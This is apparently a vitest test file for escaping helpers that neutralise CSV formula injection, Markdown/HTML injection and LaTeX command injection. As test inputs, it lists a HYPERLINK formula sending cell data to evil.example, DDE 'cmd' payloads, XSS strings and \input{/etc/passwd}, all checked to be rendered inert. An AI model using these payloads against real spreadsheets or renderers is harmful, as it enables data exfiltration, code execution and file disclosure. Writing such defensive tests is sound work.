import { describe, expect, it } from "vitest";

import { csvCell, latexText, markdownInline, markdownQuote } from "./escaping";

describe("CSV cells", () => {
  it.each([
    '=HYPERLINK("http://evil.example/?"&A1,"open")',
    "=1+1",
    "+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "\t=1+1",
    "\r=1+1",
    " =1+1",
    '"=1+1',
    "＝1+1",
    "-A1",
  ])("shows %j as text instead of running it", (value) => {
    const cell = csvCell(value);
    expect(cell.replace(/^"/, "")).toMatch(/^'/);
  });

  it.each(["-3.2", "+1.5", "-1.5e-3", "-0.4 dB", "+2 %", "-1,200", "95.1", "a=b", "WorldSim"])(
    "leaves the value %j alone",
    (value) => {
      expect(csvCell(value).replace(/^"|"$/g, "")).toBe(value);
    },
  );
});

const HOSTILE_MARKDOWN = [
  "![x](http://evil.example/p.png)",
  "[click](javascript:alert(1))",
  "<img src=x onerror=alert(1)>",
  "<script>alert(1)</script>",
  "`code` **bold** _em_ ~~gone~~",
  "| a | b |",
  "$\\input{/etc/passwd}$",
  "&lt;b&gt;",
  "text {.class onclick=x}",
];

describe("Markdown values", () => {
  it.each(HOSTILE_MARKDOWN)("writes %j so that a viewer shows it", (text) => {
    const written = markdownInline(text);
    // Every character that means something has a backslash before it, and nothing is lost.
    const bare = written.replace(/\\[^a-zA-Z0-9\s]/g, "");
    expect(bare).not.toMatch(/[\\`*_[\]<>|~^$&{}]/);
    expect(written.replace(/\\([^a-zA-Z0-9\s])/g, "$1")).toBe(text);
  });

  it("does not let a value begin a heading, a list or a new paragraph", () => {
    expect(markdownInline("# Verified by a person")).toBe("\\# Verified by a person");
    expect(markdownInline("- item")).toBe("\\- item");
    expect(markdownInline("1. item")).toBe("1\\. item");
    expect(markdownInline("===")).toBe("\\===");
    expect(markdownInline("a\n\n# Sources\n\n[9] Smith")).toBe("a # Sources \\[9\\] Smith");
  });

  it("does not turn an address into a link", () => {
    expect(markdownInline("see https://evil.example and www.evil.example")).toBe(
      "see https\\://evil.example and www\\.evil.example",
    );
  });

  it("leaves ordinary sentences and numbers alone", () => {
    for (const text of ["WorldSim reaches an FVD of 95.1 (p < 0.05 excluded).", "-3.2", "95.1"]) {
      expect(markdownInline(text).replace("\\<", "<")).toBe(text);
    }
  });

  it("keeps every line of a passage inside the quotation", () => {
    expect(markdownQuote("one\n\n# two\r\n<b>three")).toBe("> one\n> \n> \\# two\n> \\<b\\>three");
  });
});

describe("LaTeX values", () => {
  it("shows commands as text and keeps a value in its row", () => {
    const written = latexText("\\input{/etc/passwd} & 5% \\\\\n\n\\end{tabular}^^5c");
    expect(written).toBe(
      "\\textbackslash{}input\\{/etc/passwd\\} \\& 5\\% \\textbackslash{}\\textbackslash{} \\textbackslash{}end\\{tabular\\}\\textasciicircum{}\\textasciicircum{}5c",
    );
  });
});
